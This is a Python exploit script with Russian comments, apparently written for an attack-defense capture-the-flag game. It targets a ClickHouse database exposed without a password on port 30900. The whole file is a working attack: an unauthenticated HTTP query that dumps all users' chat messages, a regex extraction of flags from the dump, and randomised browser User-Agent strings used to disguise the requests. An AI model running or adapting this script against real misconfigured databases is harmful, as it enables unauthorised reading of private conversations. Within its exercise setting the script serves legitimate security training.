#!/usr/bin/env python3
"""Уязвимость V1: ClickHouse без аутентификации.

Мисконфигурация: база развёрнута с пустым паролем пользователя default и
принимает подключения с любого адреса, а её HTTP-интерфейс (8123) выставлен
наружу NodePort'ом. Платформа хранит всю переписку в таблице zabluzh.messages,
поэтому посторонний читает чаты всех пользователей.

Эксплуатация: запрос к http://<host>:30900/?query=... выгружает содержимое
сообщений; флаги вытаскиваются из ответа регулярным выражением формата флага.

Использование: ./sploit_1_clickhouse.py <host> [--port 30900] [--query "..."]
"""
from __future__ import annotations

import argparse
import http.client
import re
import sys
import urllib.parse

FLAG_PATTERNS = [
    re.compile(r"\bZ[A-Z0-9]{28,30}="),
    re.compile(r"\b[A-Z0-9]{31}="),
    re.compile(r"\b[A-Za-z0-9_]{2,10}\{[A-Za-z0-9_+\-]{6,}\}"),
]

DEFAULT_QUERY = "SELECT user_id, role, content FROM zabluzh.messages FORMAT TSV"


try:
    from fake_useragent import UserAgent
except ImportError:
    UserAgent = None

FALLBACK_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

_UA = None


def user_agent():
    global _UA
    if _UA is None:
        if UserAgent is not None:
            try:
                _UA = UserAgent().random
            except Exception:
                _UA = ""
        if not _UA:
            import random as _random

            _UA = _random.choice(FALLBACK_UAS)
    return _UA

def extract_flags(text):
    found = set()
    for pattern in FLAG_PATTERNS:
        found.update(pattern.findall(text))
    return found


def clickhouse_http(host, port, query, timeout=15.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request("GET", "/?" + urllib.parse.urlencode({"query": query}),
                    headers={"User-Agent": user_agent()})
        resp = conn.getresponse()
        return resp.status, resp.read().decode("utf-8", "replace")
    finally:
        conn.close()


def main() -> int:
    parser = argparse.ArgumentParser(description="ClickHouse без пароля: дамп всех сообщений")
    parser.add_argument("host", help="IP или домен атакуемой команды")
    parser.add_argument("--port", type=int, default=30900)
    parser.add_argument("--query", default=DEFAULT_QUERY)
    args = parser.parse_args()

    status, body = clickhouse_http(args.host, args.port, args.query)
    if status != 200:
        print(f"[!] ClickHouse вернул HTTP {status}: {body[:200]}", file=sys.stderr)
        return 1

    print("[+] ClickHouse доступен без аутентификации, сырой дамп:")
    print(body[:2000])

    flags = sorted(extract_flags(body))
    print(f"\n[+] извлечено флагов: {len(flags)}")
    for flag in flags:
        print(flag, flush=True)
    return 0 if flags else 2


if __name__ == "__main__":
    raise SystemExit(main())
